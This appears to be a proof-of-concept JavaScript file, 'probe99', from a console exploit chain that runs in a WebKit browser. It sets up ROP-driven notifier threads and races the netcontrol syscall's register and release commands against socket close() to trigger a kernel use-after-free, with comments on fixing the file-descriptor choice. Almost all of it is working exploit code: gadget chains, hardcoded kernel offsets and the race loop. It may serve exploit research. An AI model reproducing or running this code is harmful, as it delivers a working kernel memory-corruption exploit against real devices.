// probe99 — netcontrol race with real socket fds (dynamic enumeration).
//
// probe98 showed socket() returns fd 7, not 5: fds 5/6 are WebKit's own
// sockets. probe97 hardcoded fd 5, so it registered WebKit's socket and
// close(5) killed the beacon IPC; the race never touched our socket.
//
// Fix: poc_prepare() runs after stack capture and can make real native calls,
// so it creates the victim sockets here and records their actual fds. The plan
// then registers, releases and closes each real fd. Nothing hardcoded, no
// WebKit fd is touched.
//
// Six sockets, three notifier threads, six rounds of
//   register(ifindex 1) -> 1 ms sleep -> cmd 7 -> close(fd)
// The free happens at close; a notifier that copied the slot pointer just
// before cmd 7 clears it uses the socket after it is freed.
//
// WARNING: this is the UAF experiment and can panic/reboot the console.
// Post-chain results also print on the on-screen console (poc_screen), so the
// diagnostics survive a beacon outage.
const P99_IFINDEX = 1;
const P99_SOCKETS = 6;
const P99_THREADS = 3;

let P99_fds = [];
let P99_bufs = [];

function poc_prepare() {
  P99_fds = [];
  P99_bufs = [];
  for (let i = 0; i < P99_SOCKETS; i++) {
    try {
      const fd = Number(native_syscall(SYSCALL.socket, [2, 1, 0]));
      if (!(fd >= 0)) break;
      const buf = malloc(8);
      write64(buf, fd);
      P99_fds.push(fd);
      P99_bufs.push(buf);
    } catch (socket_error) {
      break;
    }
  }
}

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const w = (a, v) => write64(a, v);
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  if (!P99_fds.length) throw new Error('P99_NO_SOCKET');

  const NLC = b + 0x1d570; // syscall 99
  const THR = b + 0x1d470; // syscall 455

  const dummy = m(4); // cmd 0x20000010 readable buffer
  const ts = m(0x10);
  w(ts, 0);
  w(ts + 8, 1000000); // 1 ms

  // Notifier thread: loop cmd 0x20000010 through the netcontrol stub.
  const mkThread = () => {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const H = st + 0x400;
    let ci = 0;
    const e = (x) => {
      w(H + ci * 8, x);
      ci++;
    };
    const pr = (g, x) => {
      e(g);
      e(x);
    };
    pr(t.pop_rdi, P99_IFINDEX);
    pr(t.pop_rsi, 0x20000010);
    pr(t.pop_rdx, dummy);
    pr(t.pop_rcx, 4);
    e(NLC);
    e(t.pop_rsp);
    e(H); // loop forever

    const param = m(0x68);
    w(param, t.pop_rax);
    w(param + 0x10, st);
    w(param + 0x18, 0x400);
    w(param + 0x20, tl);
    w(param + 0x30, ct);
    w(param + 0x38, pt);
    return param;
  };

  const calls = [];
  const regStub = (idx, buf, tag) => calls.push({ address: NLC, args: [idx, 0x20000003, buf, 8], tag });
  const relStub = (idx, buf, tag) => calls.push({ address: NLC, args: [idx, 0x20000007, buf, 8], tag });
  const regWrap = (idx, buf, tag) =>
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [idx, 0x20000003, buf, 8, 0, 0], tag });
  const relWrap = (idx, buf, tag) =>
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [idx, 0x20000007, buf, 8, 0, 0], tag });
  const sleep = () => calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep' });
  const close = (fd, tag) => calls.push({ rax: 6, address: t.syscall_wrapper, args: [fd, 0, 0, 0, 0, 0], tag });

  // Balanced diagnostics on the first real socket, before the threads start.
  regWrap(P99_IFINDEX, P99_bufs[0], 'regW1');
  relWrap(P99_IFINDEX, P99_bufs[0], 'relW1');
  regStub(P99_IFINDEX, P99_bufs[0], 'regS1');
  relStub(P99_IFINDEX, P99_bufs[0], 'relS1');
  regStub(-1, P99_bufs[0], 'regS-1');
  relStub(-1, P99_bufs[0], 'relS-1');

  // Notifier threads.
  for (let i = 0; i < P99_THREADS; i++) {
    calls.push({ address: THR, args: [mkThread(), 0x68], tag: 'thr' + i });
  }

  // Race rounds, one real fd each.
  for (let i = 0; i < P99_fds.length; i++) {
    const fd = P99_fds[i];
    const buf = P99_bufs[i];
    regStub(P99_IFINDEX, buf, 'reg#' + fd);
    sleep();
    relStub(P99_IFINDEX, buf, 'rel#' + fd);
    close(fd, 'cls#' + fd);
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
